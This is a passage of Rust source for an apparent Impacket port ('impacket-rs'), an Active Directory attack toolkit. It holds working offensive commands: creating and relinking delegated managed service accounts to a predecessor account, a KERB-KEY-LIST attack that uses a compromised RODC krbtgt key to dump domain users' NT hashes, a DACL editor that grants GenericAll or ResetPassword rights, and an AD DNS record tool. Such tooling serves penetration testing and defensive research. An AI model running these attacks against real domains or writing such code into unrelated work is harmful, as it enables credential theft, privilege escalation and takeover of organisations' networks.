                Some(ou) => ou,
                None => {
                    eprintln!("[-] Target OU is required for dMSA creation. Specify -target-ou <OU_DN>");
                    std::process::exit(1);
                }
            };
            let dmsa_name = dmsa_name.unwrap_or_else(|| {
                let rand_id = impacket_core::encode_hex(&impacket_crypto::sha256(b"dmsa_rand_name")[..4]);
                format!("dMSA-{}", rand_id.to_uppercase())
            });

            let target_filter = impacket_ldap::filter_equality("sAMAccountName", &target_account);
            let target_entries = client.search(
                &base_dn,
                impacket_ldap::SearchScope::WholeSubtree,
                &target_filter,
                &["distinguishedName"],
            ).unwrap_or_default();

            let target_dn = match target_entries.first() {
                Some(e) => e.dn.clone(),
                None => {
                    eprintln!("[-] Target predecessor account '{}' not found in domain.", target_account);
                    std::process::exit(1);
                }
            };

            let allowed_user = principals_allowed.unwrap_or_else(|| spec.username.clone());
            let user_filter = impacket_ldap::filter_equality("sAMAccountName", &allowed_user);
            let user_entries = client.search(
                &base_dn,
                impacket_ldap::SearchScope::WholeSubtree,
                &user_filter,
                &["objectSid"],
            ).unwrap_or_default();

            let principal_sid = match user_entries.first().and_then(|e| e.get_first_raw("objectSid")).and_then(|b| RpcSid::from_le_bytes(b).ok()) {
                Some(s) => s,
                None => {
                    eprintln!("[-] Could not resolve objectSid for allowed principal '{}'.", allowed_user);
                    std::process::exit(1);
                }
            };

            println!("[*] Creating dMSA '{}' under '{}'...", dmsa_name, target_ou);
            println!("[*] Linking predecessor account: {}", target_dn);
            println!("[*] Granting managed password retrieval to: {} ({})", allowed_user, principal_sid);

            let dns_fqdn = dns_hostname.as_deref().unwrap_or(&spec.domain);
            match add_dmsa(&mut client, &target_ou, &dmsa_name, &target_dn, &principal_sid, dns_fqdn) {
                Ok(dn) => {
                    println!("[+] Successfully created dMSA account!");
                    println!("  Distinguished Name : {}", dn);
                    println!("  sAMAccountName     : {}$", dmsa_name.trim_end_matches('$'));
                    println!("  Predecessor Link   : {}", target_dn);
                    println!("  Migration State    : 2 (Active/Migration)");
                }
                Err(e) => eprintln!("[-] Failed to create dMSA: {}", e),
            }
        }
        "delete" => {
            let target_ou = match target_ou {
                Some(ou) => ou,
                None => {
                    eprintln!("[-] Target OU is required for dMSA deletion. Specify -target-ou <OU_DN>");
                    std::process::exit(1);
                }
            };
            let dmsa_name = match dmsa_name {
                Some(n) => n,
                None => {
                    eprintln!("[-] dMSA name is required for deletion. Specify -dmsa-name <NAME>");
                    std::process::exit(1);
                }
            };
            println!("[*] Deleting dMSA '{}' from '{}'...", dmsa_name, target_ou);
            match delete_dmsa(&mut client, &target_ou, &dmsa_name) {
                Ok(_) => println!("[+] Successfully deleted dMSA '{}'.", dmsa_name),
                Err(e) => eprintln!("[-] Failed to delete dMSA: {}", e),
            }
        }
        "modify" => {
            let target_ou = match target_ou {
                Some(ou) => ou,
                None => {
                    eprintln!("[-] Target OU is required for dMSA modification. Specify -target-ou <OU_DN>");
                    std::process::exit(1);
                }
            };
            let dmsa_name = match dmsa_name {
                Some(n) => n,
                None => {
                    eprintln!("[-] dMSA name is required for modification. Specify -dmsa-name <NAME>");
                    std::process::exit(1);
                }
            };
            let dmsa_dn = format!("CN={},{}", dmsa_name.trim_end_matches('$'), target_ou);

            let target_filter = impacket_ldap::filter_equality("sAMAccountName", &target_account);
            let target_entries = client.search(
                &base_dn,
                impacket_ldap::SearchScope::WholeSubtree,
                &target_filter,
                &["distinguishedName"],
            ).unwrap_or_default();

            let target_dn = match target_entries.first() {
                Some(e) => e.dn.clone(),
                None => {
                    eprintln!("[-] New predecessor account '{}' not found in domain.", target_account);
                    std::process::exit(1);
                }
            };

            println!("[*] Modifying dMSA predecessor link on '{}' to '{}'...", dmsa_dn, target_dn);
            match modify_dmsa_predecessor(&mut client, &dmsa_dn, &target_dn) {
                Ok(_) => println!("[+] Successfully updated predecessor link to '{}'.", target_dn),
                Err(e) => eprintln!("[-] Failed to modify dMSA: {}", e),
            }
        }
        other => {
            eprintln!("[-] Unknown action '{}'. Supported: search, add, delete, modify", other);
            std::process::exit(1);
        }
    }

    client.unbind().ok();
}

fn cmd_keylistattack(args: &[String]) {
    use impacket_core::decode_hex;
    use impacket_krb5::keylist::{dump_user_keylist_live, find_nthash};
    use impacket_msrpc::samr::SamrClient;
    use std::time::Duration;

    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("usage: impacket-rs keylistattack [target] -rodcNo <NO> -rodcKey <KEY> [options]");
        println!();
        println!("Performs the KERB-KEY-LIST-REQ attack (MS-KILE) to dump domain user secrets");
        println!("using a compromised Read-Only Domain Controller (RODC) account key.");
        println!();
        println!("positional arguments:");
        println!("  target                [[domain/]username[:password]@]<targetName or address>");
        println!();
        println!("options:");
        println!("  -rodcNo <NO>          RODC account number (e.g. 20000, required)");
        println!("  -rodcKey <KEY>        RODC krbtgt AES256/AES128 key in hex (required)");
        println!("  -rodc-etype <ETYPE>   RODC key encryption type (18=AES256, 17=AES128, 23=RC4)");
        println!("  -t, -target <USER>    Specific target username or username:rid (e.g. victim:1103)");
        println!("  -tf <FILE>            File with target usernames to attack (one per line)");
        println!("  -domain <DOMAIN>      Active Directory domain name");
        println!("  -domain-sid <SID>     Domain SID (e.g. S-1-5-21-...)");
        println!("  -kdc <HOST>           KDC hostname or IP (default: target host)");
        println!("  -dc-ip <IP>           IP address of domain controller");
        println!("  -full                 Output all dumped encryption keys in addition to NT hash");
        std::process::exit(1);
    }

    let mut rodc_no: Option<u32> = None;
    let mut rodc_key_hex: Option<String> = None;
    let mut rodc_etype: Option<i32> = None;
    let mut target_user: Option<String> = None;
    let mut target_file: Option<String> = None;
    let mut explicit_domain: Option<String> = None;
    let mut explicit_domain_sid: Option<String> = None;
    let mut explicit_kdc: Option<String> = None;
    let mut full_output = false;
    let mut non_flag_args = Vec::new();

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-rodcNo" | "-rodc-no" | "-rodcno" if i + 1 < args.len() => {
                rodc_no = args[i + 1].parse().ok();
                i += 2;
            }
            "-rodcKey" | "-rodc-key" | "-rodckey" if i + 1 < args.len() => {
                rodc_key_hex = Some(args[i + 1].clone());
                i += 2;
            }
            "-rodc-etype" | "-etype" if i + 1 < args.len() => {
                rodc_etype = args[i + 1].parse().ok();
                i += 2;
            }
            "-t" | "-target" | "-target-user" if i + 1 < args.len() => {
                target_user = Some(args[i + 1].clone());
                i += 2;
            }
            "-tf" | "-target-file" if i + 1 < args.len() => {
                target_file = Some(args[i + 1].clone());
                i += 2;
            }
            "-domain" | "-d" if i + 1 < args.len() => {
                explicit_domain = Some(args[i + 1].clone());
                i += 2;
            }
            "-domain-sid" | "-sid" if i + 1 < args.len() => {
                explicit_domain_sid = Some(args[i + 1].clone());
                i += 2;
            }
            "-kdc" | "-dc-ip" if i + 1 < args.len() => {
                explicit_kdc = Some(args[i + 1].clone());
                i += 2;
            }
            "-full" => {
                full_output = true;
                i += 1;
            }
            _ => {
                if !args[i].starts_with('-') {
                    non_flag_args.push(args[i].clone());
                }
                i += 1;
            }
        }
    }

    let rodc_no = match rodc_no {
        Some(no) => no,
        None => {
            eprintln!("[-] Missing required argument -rodcNo <NO>");
            std::process::exit(1);
        }
    };

    let rodc_key_raw = match rodc_key_hex {
        Some(k) => k,
        None => {
            eprintln!("[-] Missing required argument -rodcKey <KEY_HEX>");
            std::process::exit(1);
        }
    };

    let rodc_key = match decode_hex(rodc_key_raw.trim_start_matches("0x")) {
        Ok(k) => k,
        Err(e) => {
            eprintln!("[-] Invalid hex in -rodcKey: {}", e);
            std::process::exit(1);
        }
    };

    let etype = rodc_etype.unwrap_or(if rodc_key.len() == 16 {
        17
    } else {
        18
    });

    // Resolve target spec if provided
    let spec_opt = if !non_flag_args.is_empty() {
        parse_target_with_hashes(&non_flag_args).ok()
    } else {
        None
    };

    let domain = explicit_domain
        .or_else(|| {
            spec_opt
                .as_ref()
                .map(|s| s.domain.clone())
                .filter(|d| !d.is_empty())
        })
        .unwrap_or_default();

    if domain.is_empty() {
        eprintln!("[-] Domain is required. Specify target domain (e.g. contoso.com/user@dc) or -domain <DOMAIN>");
        std::process::exit(1);
    }

    let kdc_host = explicit_kdc
        .or_else(|| spec_opt.as_ref().map(|s| s.effective_target_ip().to_string()))
        .unwrap_or_else(|| domain.clone());

    let mut targets: Vec<(String, Option<u32>)> = Vec::new();
    let mut domain_sid = explicit_domain_sid;

    if let Some(user_arg) = target_user {
        if let Some((user, rid_str)) = user_arg.split_once(':') {
            targets.push((user.to_string(), rid_str.parse().ok()));
        } else {
            targets.push((user_arg, None));
        }
    } else if let Some(file_path) = target_file {
        match std::fs::read_to_string(&file_path) {
            Ok(content) => {
                for line in content.lines() {
                    let line = line.trim();
                    if line.is_empty() || line.starts_with('#') {
                        continue;
                    }
                    if let Some((user, rid_str)) = line.split_once(':') {
                        targets.push((user.to_string(), rid_str.parse().ok()));
                    } else {
                        targets.push((line.to_string(), None));
                    }
                }
            }
            Err(e) => {
                eprintln!("[-] Failed reading target file '{}': {}", file_path, e);
                std::process::exit(1);
            }
        }
    } else if let Some(ref spec) = spec_opt {
        // Enumerate users via SAMR on DC
        println!("[*] Connecting to SAMR on {} to enumerate allowed replication targets...", spec.effective_target_ip());
        let samr_enum_res = (|| -> Result<Vec<(String, Option<u32>)>, CoreError> {
            let transport = open_pipe_transport(spec, "samr", IFACE_SAMR)?;
            let mut client = SamrClient::new(transport);
            let server_name = format!(r"\\{}", spec.effective_target_ip());
            let server_handle = client.connect5(&server_name, 0x0000_0230)?;

            let (_, dom_sid) = if let Some(ref d_sid_str) = domain_sid {
                let parsed_sid = impacket_ndr::RpcSid::parse(d_sid_str)?;
                (domain.clone(), parsed_sid)
            } else {
                let sid = client.lookup_domain(&server_handle, &domain)?;
                (domain.clone(), sid)
            };

            domain_sid = Some(dom_sid.to_string());
            let domain_handle = client.open_domain(&server_handle, 0x0000_0300, &dom_sid)?;

            // RID 572: Denied RODC Password Replication Group
            let mut denied_rids = vec![500, 501, 502, 503];
            if let Ok(alias_h) = client.open_alias(&domain_handle, 0x0002_0004, 572) {
                if let Ok(members) = client.get_members_in_alias(&alias_h) {
                    for sid in members {
                        if let Some(&last_sub) = sid.sub_authorities.last() {
                            if !denied_rids.contains(&last_sub) {
                                denied_rids.push(last_sub);
                            }
                        }
                    }
                }
                client.close_handle(&alias_h).ok();
            }

            let all_users = client.enumerate_users(&domain_handle, 0)?;
            let mut allowed = Vec::new();
            for u in all_users {
                if !denied_rids.contains(&u.relative_id) && !u.name.starts_with("krbtgt_") {
                    allowed.push((u.name, Some(u.relative_id)));
                }
            }
            Ok(allowed)
        })();

        match samr_enum_res {
            Ok(found) => {
                println!("[*] Found {} domain user(s) allowed for RODC replication.", found.len());
                targets = found;
            }
            Err(e) => {
                eprintln!("[-] SAMR user enumeration failed: {}. Specify targets manually with -t or -tf", e);
                std::process::exit(1);
            }
        }
    } else {
        eprintln!("[-] No target users specified. Provide target credentials for SAMR enum, or specify -t <USER> / -tf <FILE>");
        std::process::exit(1);
    }

    if targets.is_empty() {
        println!("[-] No users to attack.");
        return;
    }

    println!("[*] Executing KERB-KEY-LIST attack against KDC {} for {} target(s)...", kdc_host, targets.len());

    let now_unix = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64;

    for (user, rid_opt) in &targets {
        let res = dump_user_keylist_live(
            &kdc_host,
            88,
            &domain,
            user,
            *rid_opt,
            domain_sid.as_deref(),
            rodc_no,
            &rodc_key,
            etype,
            &[23, 18, 17],
            now_unix,
            Duration::from_secs(10),
        );

        match res {
            Ok(keys) => {
                let rid_str = rid_opt.map(|r| r.to_string()).unwrap_or_else(|| "1000".into());
                if let Some(nthash) = find_nthash(&keys) {
                    println!(
                        "{}\\{}:{}:aad3b435b51404eeaad3b435b51404ee:{}:::",
                        domain.to_uppercase(),
                        user,
                        rid_str,
                        nthash
                    );
                } else {
                    println!("[+] {}\\{} (RID {}): dumped {} keys", domain.to_uppercase(), user, rid_str, keys.len());
                }
                if full_output {
                    for (ktype, kval) in &keys {
                        println!("    etype {:<3} : {}", ktype, impacket_core::encode_hex(kval));
                    }
                }
            }
            Err(e) => {
                let err_str = e.to_string();
                if err_str.contains("0x12") || err_str.contains("KDC_ERR_CLIENT_REVOKED") || err_str.contains("KDC_ERR_TGT_REVOKED") {
                    eprintln!("[-] User {} is not allowed to have passwords replicated to RODCs", user);
                } else if err_str.contains("0x6") || err_str.contains("KDC_ERR_C_PRINCIPAL_UNKNOWN") {
                    eprintln!("[-] User {} doesn't exist", user);
                } else {
                    eprintln!("[-] {}\\{}: {}", domain, user, e);
                }
            }
        }
    }
}

fn cmd_dacledit(args: &[String]) {
    use impacket_ldap::dacledit::{grant_right, read_dacl, revoke_rights, DaclRight};
    use impacket_ldap::LdapClient;
    use impacket_ndr::RpcSid;

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs dacledit <TARGET> -target-dn <DN> [-action read|write|remove] [-trustee-sid <SID>] [-right <RIGHT>] [-hashes LM:NT]");
        eprintln!("  Rights: GenericAll, WriteDacl, WriteOwner, ResetPassword");
        eprintln!("  Examples:");
        eprintln!("    impacket-rs dacledit corp.contoso.com/admin:pass@dc01 -target-dn \"CN=Domain Admins,CN=Users,DC=corp,DC=contoso,DC=com\" -action read");
        eprintln!("    impacket-rs dacledit corp.contoso.com/admin:pass@dc01 -target-dn \"CN=targetUser,CN=Users,DC=corp,DC=contoso,DC=com\" -action write -trustee-sid S-1-5-21-123-456-789-1105 -right GenericAll");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut target_dn: Option<String> = None;
    let mut action = "read".to_string();
    let mut trustee_sid: Option<RpcSid> = None;
    let mut dacl_right = DaclRight::GenericAll;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-target-dn" | "-dn" if i + 1 < args.len() => {
                target_dn = Some(args[i + 1].clone());
                i += 2;
            }
            "-action" if i + 1 < args.len() => {
                action = args[i + 1].to_lowercase();
                i += 2;
            }
            "-trustee-sid" | "-sid" if i + 1 < args.len() => {
                match RpcSid::parse(&args[i + 1]) {
                    Ok(s) => trustee_sid = Some(s),
                    Err(e) => {
                        eprintln!("[-] Invalid trustee SID '{}': {}", args[i + 1], e);
                        std::process::exit(1);
                    }
                }
                i += 2;
            }
            "-right" if i + 1 < args.len() => {
                if let Some(r) = DaclRight::parse(&args[i + 1]) {
                    dacl_right = r;
                } else {
                    eprintln!("[-] Unknown DACL right '{}': choose GenericAll, WriteDacl, WriteOwner, or ResetPassword", args[i + 1]);
                    std::process::exit(1);
                }
                i += 2;
            }
            _ => i += 1,
        }
    }

    let dn = match target_dn {
        Some(d) => d,
        None => {
            eprintln!("[-] Missing mandatory parameter: -target-dn <DN>");
            std::process::exit(1);
        }
    };

    let host = spec.effective_target_ip();
    let addr = format!("{}:389", host);
    println!("[*] Connecting to LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    }

    match action.as_str() {
        "read" => {
            println!("[*] Reading DACL of '{}'...", dn);
            match read_dacl(&mut client, &dn) {
                Ok(sd) => {
                    if let Some(dacl) = sd.dacl {
                        println!("[+] DACL contains {} ACE(s):", dacl.aces.len());
                        for (idx, ace) in dacl.aces.iter().enumerate() {
                            let type_str = match ace.ace_type {
                                0x00 => "ACCESS_ALLOWED",
                                0x01 => "ACCESS_DENIED",
                                0x05 => "ACCESS_ALLOWED_OBJECT",
                                _ => "OTHER",
                            };
                            println!("  [{}] Type: {} | Mask: 0x{:08X} | Trustee: {}", idx + 1, type_str, ace.mask, ace.sid);
                        }
                    } else {
                        println!("[*] Object does not have a DACL.");
                    }
                }
                Err(e) => eprintln!("[-] DACL read failed: {}", e),
            }
        }
        "write" => {
            let trustee = match trustee_sid {
                Some(s) => s,
                None => {
                    eprintln!("[-] -action write requires -trustee-sid <SID>");
                    std::process::exit(1);
                }
            };
            println!("[*] Granting {:?} on '{}' to trustee '{}'...", dacl_right, dn, trustee);
            match grant_right(&mut client, &dn, &trustee, dacl_right) {
                Ok(()) => println!("[+] DACL modification written successfully!"),
                Err(e) => eprintln!("[-] DACL modification failed: {}", e),
            }
        }
        "remove" => {
            let trustee = match trustee_sid {
                Some(s) => s,
                None => {
                    eprintln!("[-] -action remove requires -trustee-sid <SID>");
                    std::process::exit(1);
                }
            };
            println!("[*] Revoking ACEs for trustee '{}' from '{}'...", trustee, dn);
            match revoke_rights(&mut client, &dn, &trustee) {
                Ok(count) => println!("[+] Revoked {} ACE(s) matching trustee.", count),
                Err(e) => eprintln!("[-] DACL revoke failed: {}", e),
            }
        }
        other => eprintln!("[-] Unknown action '{}': choose read, write, or remove", other),
    }

    client.unbind().ok();
}

fn cmd_dnstool(args: &[String]) {
    use impacket_ldap::{
        add_dns_node, delete_dns_node, format_dns_record_data, list_dns_zones, modify_dns_node,
        query_dns_node, tombstone_dns_node, DnsRecordData, DnsRecordType, DnsRpcRecord,
        LdapClient, SearchScope, filter_present,
    };
    use std::net::{Ipv4Addr, Ipv6Addr};

    print!("{}", version::BANNER);
    if args.is_empty() {
        eprintln!("Usage: impacket-rs dnstool <TARGET> -action <query|add|modify|tombstone|delete> [options]");
        eprintln!("  Active Directory Integrated DNS record management over LDAP ([MS-DNSP])");
        eprintln!("  Options:");
        eprintln!("    -action, -a <ACT>   Action: query, add, modify, tombstone, delete (default: query)");
        eprintln!("    -record, -r <NAME>  Record / node name (e.g. 'web', 'dc01', '@', or '*' for all)");
        eprintln!("    -zone, -z <ZONE>    DNS zone name or DN (e.g. 'corp.local'). Auto-discovered if omitted");
        eprintln!("    -type, -t <TYPE>    Record type: A, AAAA, CNAME, PTR, TXT, SRV, MX (default: A)");
        eprintln!("    -data, -d <DATA>    Record payload (IP address, host name, or text)");
        eprintln!("    --ttl <SECONDS>     TTL in seconds (default: 300)");
        eprintln!("    --priority <NUM>    SRV priority (default: 0)");
        eprintln!("    --weight <NUM>      SRV weight (default: 100)");
        eprintln!("    --port <PORT>       SRV port (default: 389)");
        eprintln!("    --preference <NUM>  MX preference (default: 10)");
        eprintln!("    -tcp                Connect via LDAP TCP/389 (default)");
        eprintln!("    -ssl                Connect via LDAPS TCP/636");
        eprintln!("    -hashes LM:NT       Pass-the-Hash");
        std::process::exit(1);
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Invalid target '{}': {}", args[0], e);
            std::process::exit(1);
        }
    };

    let mut action = "query".to_string();
    let mut record_name = "*".to_string();
    let mut zone_name: Option<String> = None;
    let mut record_type_str = "A".to_string();
    let mut record_data: Option<String> = None;
    let mut ttl: u32 = 300;
    let mut srv_priority: u16 = 0;
    let mut srv_weight: u16 = 100;
    let mut srv_port: u16 = 389;
    let mut mx_pref: u16 = 10;
    let mut use_ssl = false;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-action" | "-a" if i + 1 < args.len() => {
                action = args[i + 1].to_lowercase();
                i += 2;
            }
            "-record" | "-r" if i + 1 < args.len() => {
                record_name = args[i + 1].clone();
                i += 2;
            }
            "-zone" | "-z" if i + 1 < args.len() => {
                zone_name = Some(args[i + 1].clone());
                i += 2;
            }
            "-type" | "-t" if i + 1 < args.len() => {
                record_type_str = args[i + 1].to_uppercase();
                i += 2;
            }
            "-data" | "-d" if i + 1 < args.len() => {
                record_data = Some(args[i + 1].clone());
                i += 2;
            }
            "--ttl" if i + 1 < args.len() => {
                ttl = args[i + 1].parse().unwrap_or(300);
                i += 2;
            }
            "--priority" if i + 1 < args.len() => {
                srv_priority = args[i + 1].parse().unwrap_or(0);
                i += 2;
            }
            "--weight" if i + 1 < args.len() => {
                srv_weight = args[i + 1].parse().unwrap_or(100);
                i += 2;
            }
            "--port" if i + 1 < args.len() => {
                srv_port = args[i + 1].parse().unwrap_or(389);
                i += 2;
            }
            "--preference" if i + 1 < args.len() => {
                mx_pref = args[i + 1].parse().unwrap_or(10);
                i += 2;
            }
            "-ssl" => {
                use_ssl = true;
                i += 1;
            }
            "-tcp" => {
                use_ssl = false;
                i += 1;
            }
            _ => i += 1,
        }
    }

    let host = spec.effective_target_ip();
    let port = if use_ssl { 636 } else { 389 };
    let addr = format!("{}:{}", host, port);

    println!("[*] Connecting to LDAP on {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] LDAP connection failed: {}", e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
    } else if spec.username.contains('@') || spec.username.to_uppercase().contains("DC=") {
        spec.username.clone()
    } else if !spec.domain.is_empty() {
        format!("{}@{}", spec.username, spec.domain)
    } else {
        spec.username.clone()
    };

    let password = spec.password.as_ref().map(|p| p.expose_secret()).unwrap_or("");
    if !bind_dn.is_empty() {
        println!("[*] Authenticating as '{}'...", bind_dn);
        if let Err(e) = client.bind_simple(&bind_dn, password) {
            eprintln!("[-] LDAP bind failed: {}", e);
            std::process::exit(1);
        }
        println!("[+] Bind successful.");
    }

    let domain_dn = if !spec.domain.is_empty() {
        spec.domain
            .split('.')
            .map(|p| format!("DC={}", p))
            .collect::<Vec<_>>()
            .join(",")
    } else {
        match client.search_unpaged("", SearchScope::BaseObject, &filter_present("objectClass"), &["defaultNamingContext"]) {
            Ok(entries) => {
                entries.first().and_then(|e| e.get_string("defaultNamingContext")).unwrap_or_default()
            }
            Err(_) => String::new(),
        }
    };

    if domain_dn.is_empty() {
        eprintln!("[-] Could not determine domain DN. Please specify target domain: domain/user@host");
        std::process::exit(1);
    }

    println!("[*] Resolving Active Directory DNS zones in {}...", domain_dn);
    let zones = match list_dns_zones(&mut client, &domain_dn) {
        Ok(z) => z,
        Err(e) => {
            eprintln!("[-] Failed to list DNS zones: {}", e);
            std::process::exit(1);
        }
    };

    if zones.is_empty() {
        eprintln!("[-] No AD Integrated DNS zones found in domain partitions.");
        std::process::exit(1);
    }

    let selected_zone = if let Some(ref z_req) = zone_name {
        if z_req.to_uppercase().starts_with("DC=") {
            (z_req.clone(), z_req.clone())
        } else {
            match zones.iter().find(|(name, _)| name.eq_ignore_ascii_case(z_req)) {
                Some(pair) => pair.clone(),
                None => {
                    eprintln!("[-] Zone '{}' not found. Available zones:", z_req);
                    for (z, dn) in &zones {
                        eprintln!("    - {} ({})", z, dn);
                    }
                    std::process::exit(1);
                }
            }
        }
    } else {
        let chosen = zones
            .iter()
            .find(|(name, _)| name.eq_ignore_ascii_case(&spec.domain))
            .unwrap_or(&zones[0]);
        chosen.clone()
    };

    let (zone_display, zone_dn) = selected_zone;
    println!("[+] Selected DNS zone: {} ({})", zone_display, zone_dn);

    match action.as_str() {
        "query" | "list" => {
            println!("[*] Querying DNS record(s) '{}' in zone {}...", record_name, zone_display);
            match query_dns_node(&mut client, &zone_dn, &record_name) {
                Ok(nodes) => {
                    if nodes.is_empty() {
                        println!("[*] No DNS nodes found matching '{}'.", record_name);
                    } else {
                        println!("[+] Found {} DNS node(s):", nodes.len());
                        for node in nodes {
                            let tomb_tag = if node.is_tombstoned { " (TOMBSTONED)" } else { "" };
                            println!("[*] Node: {}{}", node.node_name, tomb_tag);
                            if node.records.is_empty() {
                                println!("    (no records)");
                            } else {
                                for rec in node.records {
                                    println!(
                                        "    - {:<6} | TTL: {:<5}s | Serial: {:<6} | {}",
                                        rec.record_type.name(),
                                        rec.ttl_seconds,
                                        rec.serial,
                                        format_dns_record_data(&rec.data)
                                    );
                                }
                            }
                        }
                    }
                }
                Err(e) => eprintln!("[-] DNS query failed: {}", e),
            }
        }
        "add" | "modify" => {
            let data_str = match record_data {
                Some(d) => d,
                None => {
                    eprintln!("[-] Action '{}' requires -data <PAYLOAD>", action);
                    std::process::exit(1);
                }
            };
            if record_name == "*" {
                eprintln!("[-] Action '{}' requires a specific record name with -record <NAME>", action);
                std::process::exit(1);
            }

            let rtype = match DnsRecordType::parse_str(&record_type_str) {
                Some(t) => t,
                None => {
                    eprintln!("[-] Unsupported record type '{}'", record_type_str);
                    std::process::exit(1);
                }
            };

            let record = match rtype {
                DnsRecordType::A => {
                    match data_str.parse::<Ipv4Addr>() {
                        Ok(ip) => DnsRpcRecord::new_a(ip, ttl, 0),
                        Err(e) => {
                            eprintln!("[-] Invalid IPv4 address '{}': {}", data_str, e);
                            std::process::exit(1);
                        }
                    }
                }
                DnsRecordType::Aaaa => {
                    match data_str.parse::<Ipv6Addr>() {
                        Ok(ip) => DnsRpcRecord::new_aaaa(ip, ttl, 0),
                        Err(e) => {
                            eprintln!("[-] Invalid IPv6 address '{}': {}", data_str, e);
                            std::process::exit(1);
                        }
                    }
                }
                DnsRecordType::Cname => DnsRpcRecord::new_cname(&data_str, ttl, 0),
                DnsRecordType::Ptr => DnsRpcRecord::new_ptr(&data_str, ttl, 0),
                DnsRecordType::Txt => DnsRpcRecord::new_txt(&[&data_str], ttl, 0),
                DnsRecordType::Srv => {
                    DnsRpcRecord::new_srv(srv_priority, srv_weight, srv_port, &data_str, ttl, 0)
                }
                DnsRecordType::Mx => {
                    DnsRpcRecord {
                        record_type: DnsRecordType::Mx,
                        version: impacket_ldap::DNS_RPC_RECORD_VERSION,
                        rank: impacket_ldap::RANK_ZONE,
                        flags: 0,
                        serial: 0,
                        ttl_seconds: ttl,
                        reserved: 0,
                        timestamp: 0,
                        data: DnsRecordData::Mx {
                            preference: mx_pref,
                            exchange: data_str.clone(),
                        },
                    }
                }
                other => {
                    eprintln!("[-] Adding record type {:?} not supported directly", other);
                    std::process::exit(1);
                }
            };

            if action == "add" {
                println!("[*] Adding DNS record '{}' ({:?}: {}) to zone {}...", record_name, rtype, data_str, zone_display);
                match add_dns_node(&mut client, &zone_dn, &record_name, &record) {
                    Ok(()) => println!("[+] Successfully added DNS record '{}'.", record_name),
                    Err(e) => eprintln!("[-] Failed to add DNS record: {}", e),
                }
            } else {
                println!("[*] Modifying DNS record '{}' ({:?}: {}) in zone {}...", record_name, rtype, data_str, zone_display);
                match modify_dns_node(&mut client, &zone_dn, &record_name, &record) {
                    Ok(()) => println!("[+] Successfully modified DNS record '{}'.", record_name),
                    Err(e) => eprintln!("[-] Failed to modify DNS record: {}", e),
                }
            }
        }
        "tombstone" => {
            if record_name == "*" {
                eprintln!("[-] Action tombstone requires a specific record name with -record <NAME>");
                std::process::exit(1);
            }
            println!("[*] Tombstoning DNS node '{}' in zone {}...", record_name, zone_display);
            match tombstone_dns_node(&mut client, &zone_dn, &record_name, 0) {
                Ok(()) => println!("[+] Successfully tombstoned DNS node '{}'.", record_name),
                Err(e) => eprintln!("[-] Failed to tombstone DNS node: {}", e),
            }
        }
        "delete" => {
            if record_name == "*" {
                eprintln!("[-] Action delete requires a specific record name with -record <NAME>");
                std::process::exit(1);
            }
            println!("[*] Deleting DNS node '{}' from zone {}...", record_name, zone_display);
            match delete_dns_node(&mut client, &zone_dn, &record_name) {
                Ok(()) => println!("[+] Successfully deleted DNS node '{}'.", record_name),
                Err(e) => eprintln!("[-] Failed to delete DNS node: {}", e),
            }
        }
        other => {
            eprintln!("[-] Unknown action '{}': choose query, add, modify, tombstone, or delete", other);
        }
    }

    client.unbind().ok();
}

fn cmd_ldapclient(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs ldapclient <DOMAIN/USER[:PASSWORD]@TARGET> [options]");
        println!("       impacket-rs ldap_shell <DOMAIN/USER[:PASSWORD]@TARGET> [options]");
        println!();
        println!("Options:");
        println!("  -base <DN>           Base DN (default: discovered via RootDSE or domain)");
        println!("  -port <PORT>         LDAP port (default 389)");
        println!("  -hashes LM:NT        NTLM hash authentication (:NT)");
        println!("  -c <COMMAND>         Execute single command non-interactively and exit");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Error parsing target: {}", e);
            std::process::exit(1);
        }
    };

    let mut port: u16 = 389;
    let mut custom_base = None;
    let mut single_cmd: Option<String> = None;

    let mut i = 1;
    while i < args.len() {
        match args[i].as_str() {
            "-base" if i + 1 < args.len() => {
                custom_base = Some(args[i + 1].clone());
                i += 2;
            }
            "-port" if i + 1 < args.len() => {
                if let Ok(p) = args[i + 1].parse() {
                    port = p;
                }
                i += 2;
            }
            "-c" if i + 1 < args.len() => {
                single_cmd = Some(args[i + 1].clone());
                i += 2;
            }
            _ => i += 1,
        }
    }

    let host = spec.effective_target_ip();
    let addr = format!("{}:{}", host, port);

    println!("[*] Connecting to LDAP server at {}...", addr);
    let mut client = match LdapClient::connect(&addr, DEFAULT_TIMEOUT) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("[-] Failed to connect to LDAP server at {}: {}", addr, e);
            std::process::exit(1);
        }
    };

    let bind_dn = if spec.username.is_empty() {
        String::new()
